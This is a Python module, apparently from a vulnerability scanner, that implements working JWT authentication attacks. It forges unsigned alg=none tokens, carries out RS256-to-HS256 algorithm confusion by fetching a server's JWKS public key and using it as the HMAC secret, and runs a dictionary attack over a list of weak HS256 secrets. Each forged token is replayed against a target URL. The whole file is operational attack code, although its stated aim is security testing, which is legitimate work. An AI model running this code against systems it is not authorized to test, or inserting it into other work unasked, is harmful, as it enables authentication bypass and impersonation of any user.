"""
JWT Attack Engine
=================

Implements the high-impact JWT vulnerability classes that real-world bug-bounty
hunters actually exploit:

    1. alg=none — server accepts an unsigned token. The old check already
       catches this; we keep it here for completeness.

    2. RS256 → HS256 algorithm confusion — many libraries accept a JWT signed
       with HMAC-SHA256 (HS256) where the secret IS the server's *public* RSA
       key. The server thinks the algorithm is RS256, the library "verifies"
       with HMAC-SHA256, and the attack succeeds. This is CVE-2016-5431 and
       its long tail across PyJWT, jsonwebtoken, jose, etc.

    3. Trivial HS256 secret — a token signed with the canonical demo secret
       (`secret`, `password`, `your-256-bit-secret`, etc) means the server is
       running on default config. Treated as Critical because forging admin
       tokens is then trivial.

Each attack is implemented as a pure helper plus a high-level
`run_jwt_attacks(token, target_url, ...)` driver that returns vulnerability
dicts in the same shape the rest of the scanner uses.

NB: This module uses no third-party JWT library. We do all crypto with the
Python stdlib so the dependency surface stays small.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import logging
import re
from typing import Optional

import requests

from .verification import Confidence, build_finding, make_anchor

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# JWT primitive helpers
# ---------------------------------------------------------------------------
def _b64url_decode(seg: str) -> bytes:
    """Decode a base64url-encoded segment, restoring padding if needed."""
    seg = seg.split("=")[0]
    pad = "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg + pad)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode("ascii").rstrip("=")


def parse_jwt(token: str) -> Optional[tuple[dict, dict, str]]:
    """
    Parse a JWT and return (header, payload, signature_b64). Returns None
    if the token doesn't look like a real JWT.
    """
    try:
        parts = token.split(".")
        if len(parts) != 3:
            return None
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
        return header, payload, parts[2]
    except Exception:
        return None


def craft_alg_none(payload: dict) -> str:
    """Build an unsigned JWT (alg=none) carrying the provided payload."""
    header = {"alg": "none", "typ": "JWT"}
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."


def craft_hs256_with_key(payload: dict, hmac_secret: bytes) -> str:
    """Build an HS256 JWT signed with the given HMAC secret."""
    header = {"alg": "HS256", "typ": "JWT"}
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{h}.{p}".encode()
    sig = hmac.new(hmac_secret, signing_input, hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


# Common HS256 weak / default secrets seen in libraries, tutorials, sample apps.
COMMON_HS256_SECRETS = [
    b"secret", b"password", b"changeme", b"please_change_me",
    b"your-256-bit-secret", b"your_jwt_secret", b"supersecret",
    b"jwt_secret", b"my_secret_key", b"my-secret-key",
    b"super_secret_key_change_me",
    b"keyboardcat", b"qwerty", b"admin", b"test",
    b"key", b"jwt", b"secretkey",
    # Real defaults observed in popular templates:
    b"my-secret-key-12345",
    b"insecure-default-secret",
]


def discover_jwks(base_url: str, timeout: int = 4) -> Optional[dict]:
    """
    Hit the OIDC discovery / well-known endpoints to find the JWKS URI and
    pull the public keys. Returns the JWKS dict (with a "keys" list) or None.
    """
    candidates = [
        f"{base_url.rstrip('/')}/.well-known/openid-configuration",
        f"{base_url.rstrip('/')}/.well-known/jwks.json",
        f"{base_url.rstrip('/')}/jwks.json",
    ]
    for url in candidates:
        try:
            r = requests.get(url, timeout=timeout, verify=False)
            if r.status_code != 200:
                continue
            data = r.json()
            # Direct JWKS
            if isinstance(data, dict) and "keys" in data:
                return data
            # OIDC discovery doc — chase the jwks_uri
            jwks_uri = data.get("jwks_uri") if isinstance(data, dict) else None
            if jwks_uri:
                r2 = requests.get(jwks_uri, timeout=timeout, verify=False)
                if r2.status_code == 200:
                    return r2.json()
        except Exception:
            continue
    return None


def _jwk_to_pem(jwk: dict) -> Optional[bytes]:
    """
    Convert a public RSA JWK to PEM bytes. Pure-stdlib RSA modulus reconstruction:
    we DER-encode an RSAPublicKey ASN.1 structure and wrap it in PEM headers.
    Returns None if the JWK isn't a public RSA key.
    """
    if jwk.get("kty") != "RSA" or "n" not in jwk or "e" not in jwk:
        return None
    try:
        n = int.from_bytes(_b64url_decode(jwk["n"]), "big")
        e = int.from_bytes(_b64url_decode(jwk["e"]), "big")

        # Build ASN.1 DER for SubjectPublicKeyInfo (RSA)
        def _enc_int(v: int) -> bytes:
            blen = (v.bit_length() + 8) // 8 or 1
            body = v.to_bytes(blen, "big")
            if body[0] & 0x80:
                body = b"\x00" + body
            return b"\x02" + _enc_len(len(body)) + body

        def _enc_len(n: int) -> bytes:
            if n < 128:
                return bytes([n])
            b = n.to_bytes((n.bit_length() + 7) // 8, "big")
            return bytes([0x80 | len(b)]) + b

        # RSAPublicKey SEQUENCE { modulus INTEGER, publicExponent INTEGER }
        rsa_seq = _enc_int(n) + _enc_int(e)
        rsa_pub = b"\x30" + _enc_len(len(rsa_seq)) + rsa_seq

        # SubjectPublicKeyInfo SEQUENCE { AlgorithmIdentifier, BIT STRING }
        # AlgorithmIdentifier for rsaEncryption: 1.2.840.113549.1.1.1, NULL params
        alg_id = bytes.fromhex("300d06092a864886f70d0101010500")
        bit_string = b"\x03" + _enc_len(len(rsa_pub) + 1) + b"\x00" + rsa_pub
        spki = b"\x30" + _enc_len(len(alg_id) + len(bit_string)) + alg_id + bit_string

        # PEM wrap
        b64 = base64.b64encode(spki).decode("ascii")
        chunks = "\n".join(b64[i:i + 64] for i in range(0, len(b64), 64))
        return f"-----BEGIN PUBLIC KEY-----\n{chunks}\n-----END PUBLIC KEY-----\n".encode()
    except Exception:
        return None


# ---------------------------------------------------------------------------
# Per-attack drivers
# ---------------------------------------------------------------------------
def _test_token(test_url: str, token: str, original_headers: dict, timeout: int = 5) -> Optional[int]:
    """
    Replay `test_url` with the forged token in place of the original Bearer.
    Returns the status code or None on network error.
    """
    headers = dict(original_headers or {})
    headers["Authorization"] = f"Bearer {token}"
    try:
        r = requests.get(test_url, headers=headers, timeout=timeout, verify=False)
        return r.status_code
    except Exception:
        return None


def attack_alg_none(token: str, test_url: str, original_headers: dict) -> Optional[dict]:
    """
    Forge an unsigned token and try it. If the server returns the same 2xx
    response it gave the legit token, the library accepts alg=none.
    """
    parsed = parse_jwt(token)
    if not parsed:
        return None
    _, payload, _ = parsed
    forged = craft_alg_none(payload)
    code = _test_token(test_url, forged, original_headers)
    if code and 200 <= code < 300:
        return build_finding(
            name="JWT Algorithm Confusion (alg=none accepted)",
            severity="Critical",
            description=(
                "The target accepted an unsigned JWT (`alg=none`). An attacker "
                "can forge a token with arbitrary claims (admin role, any user id) "
                "without knowing any secret. [Violates API2:2023]"
            ),
            cvss=9.8, owasp="API2:2023 Broken Authentication",
            confidence=Confidence.DEFINITIVE,
            evidence={"attack": "alg=none", "status": code, "forged_token": forged[:60] + "..."},
        )
    return None


def attack_rs256_to_hs256(token: str, test_url: str, original_headers: dict, jwks: dict) -> Optional[dict]:
    """
    RS256 → HS256 confusion. For each public RSA key in JWKS, sign a forged
    token using the *PEM-encoded public key* as the HMAC secret and try the
    server. Any 2xx confirms the classic Auth0/PyJWT confusion bug.
    """
    parsed = parse_jwt(token)
    if not parsed:
        return None
    header, payload, _ = parsed
    if str(header.get("alg", "")).upper() != "RS256":
        return None

    for jwk in (jwks.get("keys") or []):
        pem = _jwk_to_pem(jwk)
        if not pem:
            continue
        for variant in (pem, pem.strip(), pem.strip() + b"\n"):
            forged = craft_hs256_with_key(payload, variant)
            code = _test_token(test_url, forged, original_headers)
            if code and 200 <= code < 300:
                return build_finding(
                    name="JWT Algorithm Confusion (RS256→HS256)",
                    severity="Critical",
                    description=(
                        "The target verified an HS256-signed JWT using its own "
                        "RSA public key as the HMAC secret. This is the classic "
                        "RS256→HS256 confusion (CVE-2016-5431 class). An attacker "
                        "can mint tokens for any user. [Violates API2:2023]"
                    ),
                    cvss=9.8, owasp="API2:2023 Broken Authentication",
                    confidence=Confidence.DEFINITIVE,
                    evidence={
                        "attack": "RS256->HS256",
                        "status": code,
                        "kid": jwk.get("kid"),
                        "kty": jwk.get("kty"),
                    },
                )
    return None


def attack_weak_hs256_secret(token: str, test_url: str, original_headers: dict) -> Optional[dict]:
    """
    Try common HS256 secrets. We don't need the original signature — we just
    re-sign the payload with each candidate and send it. The server accepting
    one of these proves it's using a default/weak HMAC key.
    """
    parsed = parse_jwt(token)
    if not parsed:
        return None
    header, payload, _ = parsed
    if str(header.get("alg", "")).upper() != "HS256":
        return None

    for secret in COMMON_HS256_SECRETS:
        forged = craft_hs256_with_key(payload, secret)
        code = _test_token(test_url, forged, original_headers)
        if code and 200 <= code < 300:
            return build_finding(
                name="JWT Weak HMAC Secret",
                severity="Critical",
                description=(
                    f"The target accepted a forged HS256 token signed with the "
                    f"trivial secret `{secret.decode('utf-8', 'replace')}`. The "
                    f"JWT signing key is a default/dictionary value; an attacker "
                    f"can mint arbitrary tokens. [Violates API2:2023]"
                ),
                cvss=9.8, owasp="API2:2023 Broken Authentication",
                confidence=Confidence.DEFINITIVE,
                evidence={"attack": "weak_hs256", "secret_used": secret.decode("utf-8", "replace"), "status": code},
            )
    return None


# ---------------------------------------------------------------------------
# Public driver
# ---------------------------------------------------------------------------
def run_jwt_attacks(auth_header: str, base_url: str, test_path: str = "/api/users/me",
                    extra_headers: Optional[dict] = None, logger_fn=None) -> list[dict]:
    """
    Top-level driver. Given a Bearer token (auth_header) and a probe URL,
    runs all applicable JWT attacks and returns a list of findings.
    """
    def log(msg):
        if logger_fn: logger_fn(msg)
        logger.info(msg)

    if not auth_header or "Bearer " not in auth_header:
        return []
    token = auth_header.split(" ", 1)[1]
    parsed = parse_jwt(token)
    if not parsed:
        return []
    header, _, _ = parsed
    alg = str(header.get("alg", "")).upper()

    test_url = f"{base_url.rstrip('/')}/{test_path.lstrip('/')}"
    original = dict(extra_headers or {})

    findings: list[dict] = []

    # Attack 1 — alg=none. Always try; if the lib accepts it, game over.
    log("[*] JWT Attack: probing alg=none acceptance...")
    f = attack_alg_none(token, test_url, original)
    if f: findings.append(f)

    # Attack 2 — RS256 → HS256 confusion. Only relevant if the token is RS*-signed.
    if alg.startswith("RS") or alg.startswith("ES"):
        log("[*] JWT Attack: fetching JWKS for RS256→HS256 confusion test...")
        jwks = discover_jwks(base_url)
        if jwks:
            log(f"  [+] JWKS discovered with {len(jwks.get('keys') or [])} key(s).")
            f = attack_rs256_to_hs256(token, test_url, original, jwks)
            if f: findings.append(f)
        else:
            log("  [-] No JWKS endpoint found — skipping RS256/HS256 confusion test.")

    # Attack 3 — weak HS256 secret dictionary attack.
    if alg == "HS256":
        log("[*] JWT Attack: testing common HS256 secrets...")
        f = attack_weak_hs256_secret(token, test_url, original)
        if f: findings.append(f)

    return findings
